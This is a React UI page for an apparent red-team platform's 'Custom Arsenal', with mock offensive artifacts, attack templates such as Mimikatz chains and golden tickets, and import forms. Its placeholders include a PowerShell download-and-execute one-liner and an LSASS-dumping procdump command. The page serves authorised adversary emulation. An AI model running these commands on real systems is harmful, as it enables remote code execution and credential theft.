"use client";

import { useState } from "react";
import {
  Package,
  Shield,
  CheckCircle,
  TrendingUp,
  Search,
  Upload,
  Play,
  Trash2,
  Eye,
  FileText,
  Plus,
  Minus,
  Check,
  X,
} from "lucide-react";
import { Button } from "@/components/ui/button";
import {
  Card,
  CardHeader,
  CardTitle,
  CardDescription,
  CardContent,
} from "@/components/ui/card";
import { Badge } from "@/components/ui/badge";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Textarea } from "@/components/ui/textarea";
import {
  Select,
  SelectTrigger,
  SelectValue,
  SelectContent,
  SelectItem,
} from "@/components/ui/select";
import {
  Tabs,
  TabsList,
  TabsTrigger,
  TabsContent,
} from "@/components/ui/tabs";
import {
  Table,
  TableHeader,
  TableBody,
  TableRow,
  TableHead,
  TableCell,
} from "@/components/ui/table";
import { Separator } from "@/components/ui/separator";

const typeColors: Record<string, string> = {
  shellcode: "bg-red-100 text-red-800",
  executable: "bg-orange-100 text-orange-800",
  script: "bg-blue-100 text-blue-800",
  config: "bg-gray-100 text-gray-800",
  payload: "bg-purple-100 text-purple-800",
  loader: "bg-yellow-100 text-yellow-800",
  dropper: "bg-pink-100 text-pink-800",
  implant: "bg-rose-100 text-rose-800",
  tool: "bg-green-100 text-green-800",
};

const categoryColors: Record<string, string> = {
  initial_access: "bg-red-100 text-red-800",
  persistence: "bg-orange-100 text-orange-800",
  credential_access: "bg-amber-100 text-amber-800",
  privilege_escalation: "bg-yellow-100 text-yellow-800",
  lateral_movement: "bg-indigo-100 text-indigo-800",
  defense_evasion: "bg-purple-100 text-purple-800",
  collection: "bg-teal-100 text-teal-800",
  exfiltration: "bg-cyan-100 text-cyan-800",
};

const automationColors: Record<string, string> = {
  full: "bg-green-100 text-green-800",
  semi: "bg-yellow-100 text-yellow-800",
  manual: "bg-gray-100 text-gray-800",
};

const platformColors: Record<string, string> = {
  windows: "bg-blue-100 text-blue-800",
  linux: "bg-green-100 text-green-800",
  macos: "bg-gray-100 text-gray-800",
  multi: "bg-purple-100 text-purple-800",
};

interface Artifact {
  id: string;
  name: string;
  type: string;
  platform: string;
  mitre: string[];
  tags: string[];
  usageCount: number;
  verified: boolean;
  hash: string;
}

interface TTPTemplate {
  id: string;
  name: string;
  description: string;
  category: string;
  platform: string;
  automationLevel: string;
  steps: number;
  requiredArtifacts: string[];
  requiredTools: string[];
  mitre: string[];
}

const mockArtifacts: Artifact[] = [
  {
    id: "art_a1b2c3d4",
    name: "custom_shellcode_x64.bin",
    type: "shellcode",
    platform: "windows",
    mitre: ["T1055.001", "T1620"],
    tags: ["evasion", "injection"],
    usageCount: 24,
    verified: true,
    hash: "e3b0c442...",
  },
  {
    id: "art_e5f6a7b8",
    name: "privesc_svc.exe",
    type: "executable",
    platform: "windows",
    mitre: ["T1543.003", "T1574.001"],
    tags: ["privesc", "service"],
    usageCount: 18,
    verified: true,
    hash: "d7a8fbb3...",
  },
  {
    id: "art_c9d0e1f2",
    name: "enum_linux.sh",
    type: "script",
    platform: "linux",
    mitre: ["T1082", "T1083"],
    tags: ["recon", "enumeration"],
    usageCount: 31,
    verified: true,
    hash: "9f86d081...",
  },
  {
    id: "art_a3b4c5d6",
    name: "reflective_loader.dll",
    type: "loader",
    platform: "windows",
    mitre: ["T1055.001", "T1129"],
    tags: ["loader", "reflective", "evasion"],
    usageCount: 15,
    verified: false,
    hash: "5e884898...",
  },
  {
    id: "art_e7f8a9b0",
    name: "lsass_dumper.py",
    type: "script",
    platform: "windows",
    mitre: ["T1003.001"],
    tags: ["credential", "lsass"],
    usageCount: 42,
    verified: true,
    hash: "6dcd4ce2...",
  },
  {
    id: "art_c1d2e3f4",
    name: "beacon_stageless.bin",
    type: "payload",
    platform: "multi",
    mitre: ["T1071.001", "T1573"],
    tags: ["c2", "https", "stageless"],
    usageCount: 27,
    verified: true,
    hash: "8d969eef...",
  },
  {
    id: "art_a5b6c7d8",
    name: "dropper_macro.vba",
    type: "dropper",
    platform: "windows",
    mitre: ["T1566.001", "T1204.002"],
    tags: ["phishing", "macro"],
    usageCount: 9,
    verified: false,
    hash: "481f6cc0...",
  },
  {
    id: "art_e9f0a1b2",
    name: "frida_hook_ssl.js",
    type: "script",
    platform: "multi",
    mitre: ["T1557", "T1040"],
    tags: ["mobile", "ssl-pinning", "frida"],
    usageCount: 36,
    verified: true,
    hash: "a49b2e1c...",
  },
];

const mockTTPs: TTPTemplate[] = [
  {
    id: "ttp_m1k2l3n4",
    name: "Custom Mimikatz Chain",
    description:
      "Full credential dumping chain using custom mimikatz build with AMSI bypass, targeting LSASS, SAM, and cached credentials.",
    category: "credential_access",
    platform: "windows",
    automationLevel: "full",
    steps: 4,
    requiredArtifacts: ["custom_shellcode_x64.bin", "lsass_dumper.py"],
    requiredTools: ["mimikatz", "procdump"],
    mitre: ["T1003.001", "T1003.002", "T1003.005"],
  },
  {
    id: "ttp_p5q6r7s8",
    name: "Persistence via Registry + Scheduled Tasks",
    description:
      "Establish persistence through registry run keys and scheduled tasks with encrypted payloads for resilience.",
    category: "persistence",
    platform: "windows",
    automationLevel: "full",
    steps: 3,
    requiredArtifacts: ["reflective_loader.dll"],
    requiredTools: ["schtasks", "reg"],
    mitre: ["T1547.001", "T1053.005"],
  },
  {
    id: "ttp_t9u0v1w2",
    name: "Linux Privesc Chain",
    description:
      "Automated Linux privilege escalation attempting SUID binaries, kernel exploits, sudo misconfigurations, and cron job abuse.",
    category: "privilege_escalation",
    platform: "linux",
    automationLevel: "semi",
    steps: 5,
    requiredArtifacts: ["enum_linux.sh"],
    requiredTools: ["linpeas", "pspy"],
    mitre: ["T1548.001", "T1068", "T1053.003"],
  },
  {
    id: "ttp_x3y4z5a6",
    name: "Phishing Payload Delivery",
    description:
      "End-to-end phishing campaign with macro-enabled document, payload staging, and callback verification.",
    category: "initial_access",
    platform: "multi",
    automationLevel: "semi",
    steps: 4,
    requiredArtifacts: ["dropper_macro.vba", "beacon_stageless.bin"],
    requiredTools: ["gophish", "evilginx"],
    mitre: ["T1566.001", "T1204.002", "T1071.001"],
  },
  {
    id: "ttp_b7c8d9e0",
    name: "AD Golden Ticket Attack",
    description:
      "Full Active Directory compromise: DCSync to extract krbtgt hash, forge golden ticket, access any resource in the domain.",
    category: "lateral_movement",
    platform: "windows",
    automationLevel: "full",
    steps: 6,
    requiredArtifacts: ["custom_shellcode_x64.bin", "lsass_dumper.py"],
    requiredTools: ["mimikatz", "rubeus", "impacket"],
    mitre: ["T1558.001", "T1003.006", "T1550.003"],
  },
  {
    id: "ttp_f1g2h3i4",
    name: "Cloud Token Harvesting",
    description:
      "Extract and abuse cloud provider tokens from metadata services, environment variables, and config files across AWS/Azure/GCP.",
    category: "credential_access",
    platform: "multi",
    automationLevel: "full",
    steps: 3,
    requiredArtifacts: [],
    requiredTools: ["pacu", "azurehound", "gcp-scanner"],
    mitre: ["T1552.005", "T1078.004", "T1538"],
  },
];

const ATOMIC_YAML_PLACEHOLDER = `attack_technique: T1059.001
display_name: PowerShell Execution
atomic_tests:
  - name: Invoke-Custom-Script
    description: Execute custom PowerShell script
    supported_platforms:
      - windows
    executor:
      name: powershell
      command: |
        IEX (New-Object Net.WebClient).DownloadString('\#{url}')
        Invoke-\#{function}
    input_arguments:
      url:
        description: URL to download
        type: Url
        default: https://example.com/script.ps1
      function:
        description: Function to invoke
        type: String
        default: Invoke-Custom`;

const CALDERA_JSON_PLACEHOLDER = `{
  "id": "custom-adversary-001",
  "name": "Custom Credential Harvester",
  "description": "Multi-step credential harvesting",
  "atomic_ordering": [
    "ability-id-1",
    "ability-id-2"
  ],
  "abilities": [
    {
      "id": "ability-id-1",
      "name": "Dump LSASS",
      "tactic": "credential-access",
      "technique_id": "T1003.001",
      "executor": {
        "platform": "windows",
        "name": "psh",
        "command": "procdump -ma lsass.exe lsass.dmp"
      }
    }
  ]
}`;

export default function CustomArsenalPage() {
  const [searchQuery, setSearchQuery] = useState("");
  const [typeFilter, setTypeFilter] = useState("all");
  const [platformFilter, setPlatformFilter] = useState("all");
  const [metadataFields, setMetadataFields] = useState([
    { key: "", value: "" },
  ]);
  const [manualSteps, setManualSteps] = useState([
    { name: "", action: "execute_artifact", command: "" },
  ]);

  const filteredArtifacts = mockArtifacts.filter((a) => {
    const matchSearch =
      !searchQuery ||
      a.name.toLowerCase().includes(searchQuery.toLowerCase()) ||
      a.tags.some((t) =>
        t.toLowerCase().includes(searchQuery.toLowerCase()),
      );
    const matchType = typeFilter === "all" || a.type === typeFilter;
    const matchPlatform =
      platformFilter === "all" || a.platform === platformFilter;
    return matchSearch && matchType && matchPlatform;
  });

  const verifiedCount = mockArtifacts.filter((a) => a.verified).length;
  const mostUsed = mockArtifacts.reduce((prev, curr) =>
    prev.usageCount > curr.usageCount ? prev : curr,
  );

  return (
    <div className="mx-auto max-w-7xl space-y-6 p-6">
      <div>
        <h1 className="text-3xl font-bold tracking-tight">Custom Arsenal</h1>
        <p className="mt-1 text-muted-foreground">
          Import your own artifacts, executables, TTPs and techniques — use them
          in operations like built-in skills
        </p>
      </div>

      <div className="grid grid-cols-4 gap-4">
        <Card>
          <CardContent className="pt-6">
            <div className="flex items-center gap-3">
              <div className="rounded-lg bg-blue-100 p-2">
                <Package className="h-5 w-5 text-blue-600" />
              </div>
              <div>
                <p className="text-2xl font-bold">{mockArtifacts.length}</p>
                <p className="text-sm text-muted-foreground">
                  Total Artifacts
                </p>
              </div>
            </div>
          </CardContent>
        </Card>
        <Card>
          <CardContent className="pt-6">
            <div className="flex items-center gap-3">
              <div className="rounded-lg bg-purple-100 p-2">
                <FileText className="h-5 w-5 text-purple-600" />
              </div>
              <div>
                <p className="text-2xl font-bold">{mockTTPs.length}</p>
                <p className="text-sm text-muted-foreground">TTP Templates</p>
              </div>
            </div>
          </CardContent>
        </Card>
        <Card>
          <CardContent className="pt-6">
            <div className="flex items-center gap-3">
              <div className="rounded-lg bg-green-100 p-2">
                <CheckCircle className="h-5 w-5 text-green-600" />
              </div>
              <div>
                <p className="text-2xl font-bold">{verifiedCount}</p>
                <p className="text-sm text-muted-foreground">Verified</p>
              </div>
            </div>
          </CardContent>
        </Card>
        <Card>
          <CardContent className="pt-6">
            <div className="flex items-center gap-3">
              <div className="rounded-lg bg-orange-100 p-2">
                <TrendingUp className="h-5 w-5 text-orange-600" />
              </div>
              <div>
                <p className="text-2xl font-bold">{mostUsed.usageCount}x</p>
                <p className="text-sm text-muted-foreground">
                  Most Used
                </p>
              </div>
            </div>
          </CardContent>
        </Card>
      </div>

      <Tabs defaultValue="artifacts">
        <TabsList>
          <TabsTrigger value="artifacts">Artifacts</TabsTrigger>
          <TabsTrigger value="ttps">TTP Templates</TabsTrigger>
          <TabsTrigger value="import">Import</TabsTrigger>
        </TabsList>

        <TabsContent value="artifacts" className="space-y-4">
          <div className="flex items-center gap-3">
            <div className="relative flex-1">
              <Search className="absolute left-3 top-1/2 h-4 w-4 -translate-y-1/2 text-muted-foreground" />
              <Input
                placeholder="Search artifacts by name or tag..."
                className="pl-9"
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
              />
            </div>
            <Select value={typeFilter} onValueChange={setTypeFilter}>
              <SelectTrigger className="w-[160px]">
                <SelectValue placeholder="Type" />
              </SelectTrigger>
              <SelectContent>
                <SelectItem value="all">All Types</SelectItem>
                <SelectItem value="shellcode">Shellcode</SelectItem>
                <SelectItem value="executable">Executable</SelectItem>
                <SelectItem value="script">Script</SelectItem>
                <SelectItem value="payload">Payload</SelectItem>
                <SelectItem value="loader">Loader</SelectItem>
                <SelectItem value="dropper">Dropper</SelectItem>
                <SelectItem value="implant">Implant</SelectItem>
                <SelectItem value="tool">Tool</SelectItem>
              </SelectContent>
            </Select>
            <Select value={platformFilter} onValueChange={setPlatformFilter}>
              <SelectTrigger className="w-[160px]">
                <SelectValue placeholder="Platform" />
              </SelectTrigger>
              <SelectContent>
                <SelectItem value="all">All Platforms</SelectItem>
                <SelectItem value="windows">Windows</SelectItem>
                <SelectItem value="linux">Linux</SelectItem>
                <SelectItem value="macos">macOS</SelectItem>
                <SelectItem value="multi">Multi</SelectItem>
              </SelectContent>
            </Select>
          </div>

          <Card>
            <CardContent className="p-0">
              <Table>
                <TableHeader>
                  <TableRow>
                    <TableHead>Name</TableHead>
                    <TableHead>Type</TableHead>
                    <TableHead>Platform</TableHead>
                    <TableHead>MITRE Techniques</TableHead>
                    <TableHead>Tags</TableHead>
                    <TableHead className="text-center">Usage</TableHead>
                    <TableHead className="text-center">Verified</TableHead>
                    <TableHead className="text-right">Actions</TableHead>
                  </TableRow>
                </TableHeader>
                <TableBody>
                  {filteredArtifacts.map((artifact) => (
                    <TableRow key={artifact.id}>
                      <TableCell className="font-medium">
                        {artifact.name}
                      </TableCell>
                      <TableCell>
                        <Badge
                          variant="secondary"
                          className={typeColors[artifact.type]}
                        >
                          {artifact.type}
                        </Badge>
                      </TableCell>
                      <TableCell>
                        <Badge
                          variant="secondary"
                          className={platformColors[artifact.platform]}
                        >
                          {artifact.platform}
                        </Badge>
                      </TableCell>
                      <TableCell>
                        <div className="flex flex-wrap gap-1">
                          {artifact.mitre.map((t) => (
                            <Badge key={t} variant="outline" className="text-xs">
                              {t}
                            </Badge>
                          ))}
                        </div>
                      </TableCell>
                      <TableCell>
                        <div className="flex flex-wrap gap-1">
                          {artifact.tags.map((tag) => (
                            <Badge
                              key={tag}
                              variant="secondary"
                              className="text-xs"
                            >
                              {tag}
                            </Badge>
                          ))}
                        </div>
                      </TableCell>
                      <TableCell className="text-center">
                        {artifact.usageCount}
                      </TableCell>
                      <TableCell className="text-center">
                        {artifact.verified ? (
                          <Check className="mx-auto h-4 w-4 text-green-600" />
                        ) : (
                          <X className="mx-auto h-4 w-4 text-red-400" />
                        )}
                      </TableCell>
                      <TableCell className="text-right">
                        <div className="flex justify-end gap-1">
                          <Button variant="ghost" size="sm">
                            <Eye className="h-4 w-4" />
                          </Button>
                          <Button variant="ghost" size="sm">
                            <Play className="h-4 w-4" />
                          </Button>
                          <Button variant="ghost" size="sm">
                            <Trash2 className="h-4 w-4 text-red-500" />
                          </Button>
                        </div>
                      </TableCell>
                    </TableRow>
                  ))}
                </TableBody>
              </Table>
            </CardContent>
          </Card>
        </TabsContent>

        <TabsContent value="ttps" className="space-y-4">
          <div className="grid grid-cols-2 gap-4">
            {mockTTPs.map((ttp) => (
              <Card key={ttp.id}>
                <CardHeader className="pb-3">
                  <div className="flex items-start justify-between">
                    <CardTitle className="text-lg">{ttp.name}</CardTitle>
                    <div className="flex gap-2">
                      <Badge className={categoryColors[ttp.category]}>
                        {ttp.category.replace("_", " ")}
                      </Badge>
                      <Badge className={automationColors[ttp.automationLevel]}>
                        {ttp.automationLevel}
                      </Badge>
                    </div>
                  </div>
                  <CardDescription>{ttp.description}</CardDescription>
                </CardHeader>
                <CardContent className="space-y-3">
                  <div className="flex items-center gap-2">
                    <Badge className={platformColors[ttp.platform]}>
                      {ttp.platform}
                    </Badge>
                    <span className="text-sm text-muted-foreground">
                      {ttp.steps} steps
                    </span>
                  </div>

                  {ttp.requiredArtifacts.length > 0 && (
                    <div>
                      <p className="mb-1 text-xs font-medium text-muted-foreground">
                        Required Artifacts
                      </p>
                      <div className="flex flex-wrap gap-1">
                        {ttp.requiredArtifacts.map((a) => (
                          <Badge key={a} variant="outline" className="text-xs">
                            {a}
                          </Badge>
                        ))}
                      </div>
                    </div>
                  )}

                  <div>
                    <p className="mb-1 text-xs font-medium text-muted-foreground">
                      Required Tools
                    </p>
                    <div className="flex flex-wrap gap-1">
                      {ttp.requiredTools.map((tool) => (
                        <Badge key={tool} variant="secondary" className="text-xs">
                          {tool}
                        </Badge>
                      ))}
                    </div>
                  </div>

                  <div>
                    <p className="mb-1 text-xs font-medium text-muted-foreground">
                      MITRE ATT&CK
                    </p>
                    <div className="flex flex-wrap gap-1">
                      {ttp.mitre.map((t) => (
                        <Badge key={t} variant="outline" className="text-xs">
                          {t}
                        </Badge>
                      ))}
                    </div>
                  </div>

                  <Separator />
                  <div className="flex gap-2">
                    <Button variant="outline" size="sm">
                      <Eye className="mr-1 h-3 w-3" />
                      View Steps
                    </Button>
                    <Button size="sm">
                      <Play className="mr-1 h-3 w-3" />
                      Run as Task
                    </Button>
                    <Button variant="outline" size="sm">
                      <FileText className="mr-1 h-3 w-3" />
                      Export as Skill
                    </Button>
                  </div>
                </CardContent>
              </Card>
            ))}
          </div>
        </TabsContent>

        <TabsContent value="import" className="space-y-4">
          <div className="grid grid-cols-2 gap-6">
            <Card>
              <CardHeader>
                <CardTitle>Import Artifact</CardTitle>
                <CardDescription>
                  Upload a custom executable, shellcode, script or config file
                </CardDescription>
              </CardHeader>
              <CardContent className="space-y-4">
                <div className="flex h-32 cursor-pointer flex-col items-center justify-center rounded-lg border-2 border-dashed border-muted-foreground/25 transition-colors hover:border-muted-foreground/50">
                  <Upload className="mb-2 h-8 w-8 text-muted-foreground" />
                  <p className="text-sm text-muted-foreground">
                    Drag & drop or click to upload
                  </p>
                  <p className="text-xs text-muted-foreground">
                    .bin .exe .dll .sh .py .ps1 .vba .js
                  </p>
                </div>

                <div className="space-y-2">
                  <Label>Name</Label>
                  <Input placeholder="Artifact name" />
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div className="space-y-2">
                    <Label>Type</Label>
                    <Select>
                      <SelectTrigger>
                        <SelectValue placeholder="Select type" />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="shellcode">Shellcode</SelectItem>
                        <SelectItem value="executable">Executable</SelectItem>
                        <SelectItem value="script">Script</SelectItem>
                        <SelectItem value="config">Config</SelectItem>
                        <SelectItem value="payload">Payload</SelectItem>
                        <SelectItem value="loader">Loader</SelectItem>
                        <SelectItem value="dropper">Dropper</SelectItem>
                        <SelectItem value="implant">Implant</SelectItem>
                        <SelectItem value="tool">Tool</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                  <div className="space-y-2">
                    <Label>Platform</Label>
                    <Select>
                      <SelectTrigger>
                        <SelectValue placeholder="Select platform" />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="windows">Windows</SelectItem>
                        <SelectItem value="linux">Linux</SelectItem>
                        <SelectItem value="macos">macOS</SelectItem>
                        <SelectItem value="multi">Multi-platform</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                </div>

                <div className="space-y-2">
                  <Label>MITRE Techniques</Label>
                  <Input placeholder="T1055.001, T1059.001, ..." />
                </div>

                <div className="space-y-2">
                  <Label>Tags</Label>
                  <Input placeholder="evasion, loader, injection, ..." />
                </div>

                <div className="space-y-2">
                  <Label>Metadata</Label>
                  {metadataFields.map((field, idx) => (
                    <div key={idx} className="flex gap-2">
                      <Input
                        placeholder="Key (e.g. arch)"
                        value={field.key}
                        onChange={(e) => {
                          const updated = [...metadataFields];
                          updated[idx] = { ...updated[idx], key: e.target.value };
                          setMetadataFields(updated);
                        }}
                      />
                      <Input
                        placeholder="Value (e.g. x64)"
                        value={field.value}
                        onChange={(e) => {
                          const updated = [...metadataFields];
                          updated[idx] = {
                            ...updated[idx],
                            value: e.target.value,
                          };
                          setMetadataFields(updated);
                        }}
                      />
                      <Button
                        variant="ghost"
                        size="sm"
                        onClick={() =>
                          setMetadataFields(
                            metadataFields.filter((_, i) => i !== idx),
                          )
                        }
                      >
                        <Minus className="h-4 w-4" />
                      </Button>
                    </div>
                  ))}
                  <Button
                    variant="outline"
                    size="sm"
                    onClick={() =>
                      setMetadataFields([
                        ...metadataFields,
                        { key: "", value: "" },
                      ])
                    }
                  >
                    <Plus className="mr-1 h-3 w-3" />
                    Add Field
                  </Button>
                </div>

                <Button className="w-full">
                  <Upload className="mr-2 h-4 w-4" />
                  Import Artifact
                </Button>
              </CardContent>
            </Card>

            <Card>
              <CardHeader>
                <CardTitle>Import TTP Template</CardTitle>
                <CardDescription>
                  Import from Atomic Red Team YAML, CALDERA JSON, or create
                  manually
                </CardDescription>
              </CardHeader>
              <CardContent>
                <Tabs defaultValue="yaml">
                  <TabsList className="w-full">
                    <TabsTrigger value="yaml" className="flex-1">
                      YAML (Atomic)
                    </TabsTrigger>
                    <TabsTrigger value="json" className="flex-1">
                      JSON (CALDERA)
                    </TabsTrigger>
                    <TabsTrigger value="manual" className="flex-1">
                      Manual
                    </TabsTrigger>
                  </TabsList>

                  <TabsContent value="yaml" className="space-y-3">
                    <Textarea
                      placeholder={ATOMIC_YAML_PLACEHOLDER}
                      className="min-h-[280px] font-mono text-xs"
                    />
                    <Button className="w-full">
                      <Upload className="mr-2 h-4 w-4" />
                      Import from YAML
                    </Button>
                  </TabsContent>

                  <TabsContent value="json" className="space-y-3">
                    <Textarea
                      placeholder={CALDERA_JSON_PLACEHOLDER}
                      className="min-h-[280px] font-mono text-xs"
                    />
                    <Button className="w-full">
                      <Upload className="mr-2 h-4 w-4" />
                      Import from JSON
                    </Button>
                  </TabsContent>

                  <TabsContent value="manual" className="space-y-3">
                    <div className="space-y-2">
                      <Label>Template Name</Label>
                      <Input placeholder="My Custom TTP" />
                    </div>
                    <div className="grid grid-cols-2 gap-3">
                      <div className="space-y-2">
                        <Label>Category</Label>
                        <Select>
                          <SelectTrigger>
                            <SelectValue placeholder="Category" />
                          </SelectTrigger>
                          <SelectContent>
                            <SelectItem value="initial_access">
                              Initial Access
                            </SelectItem>
                            <SelectItem value="execution">Execution</SelectItem>
                            <SelectItem value="persistence">
                              Persistence
                            </SelectItem>
                            <SelectItem value="privilege_escalation">
                              Privilege Escalation
                            </SelectItem>
                            <SelectItem value="defense_evasion">
                              Defense Evasion
                            </SelectItem>
                            <SelectItem value="credential_access">
                              Credential Access
                            </SelectItem>
                            <SelectItem value="lateral_movement">
                              Lateral Movement
                            </SelectItem>
                            <SelectItem value="collection">Collection</SelectItem>
                            <SelectItem value="exfiltration">
                              Exfiltration
                            </SelectItem>
                          </SelectContent>
                        </Select>
                      </div>
                      <div className="space-y-2">
                        <Label>Platform</Label>
                        <Select>
                          <SelectTrigger>
                            <SelectValue placeholder="Platform" />
                          </SelectTrigger>
                          <SelectContent>
                            <SelectItem value="windows">Windows</SelectItem>
                            <SelectItem value="linux">Linux</SelectItem>
                            <SelectItem value="macos">macOS</SelectItem>
                            <SelectItem value="multi">Multi</SelectItem>
                          </SelectContent>
                        </Select>
                      </div>
                    </div>

                    <div className="space-y-2">
                      <Label>Steps</Label>
                      {manualSteps.map((step, idx) => (
                        <div key={idx} className="flex gap-2">
                          <Input
                            placeholder={`Step ${idx + 1} name`}
                            value={step.name}
                            onChange={(e) => {
                              const updated = [...manualSteps];
                              updated[idx] = {
                                ...updated[idx],
                                name: e.target.value,
                              };
                              setManualSteps(updated);
                            }}
                          />
                          <Input
                            placeholder="Command"
                            className="font-mono text-xs"
                            value={step.command}
                            onChange={(e) => {
                              const updated = [...manualSteps];
                              updated[idx] = {
                                ...updated[idx],
                                command: e.target.value,
                              };
                              setManualSteps(updated);
                            }}
                          />
                          <Button
                            variant="ghost"
                            size="sm"
                            onClick={() =>
                              setManualSteps(
                                manualSteps.filter((_, i) => i !== idx),
                              )
                            }
                          >
                            <Minus className="h-4 w-4" />
                          </Button>
                        </div>
                      ))}
                      <Button
                        variant="outline"
                        size="sm"
                        onClick={() =>
                          setManualSteps([
                            ...manualSteps,
                            {
                              name: "",
                              action: "execute_artifact",
                              command: "",
                            },
                          ])
                        }
                      >
                        <Plus className="mr-1 h-3 w-3" />
                        Add Step
                      </Button>
                    </div>

                    <Button className="w-full">
                      <Shield className="mr-2 h-4 w-4" />
                      Create Template
                    </Button>
                  </TabsContent>
                </Tabs>
              </CardContent>
            </Card>
          </div>
        </TabsContent>
      </Tabs>
    </div>
  );
}
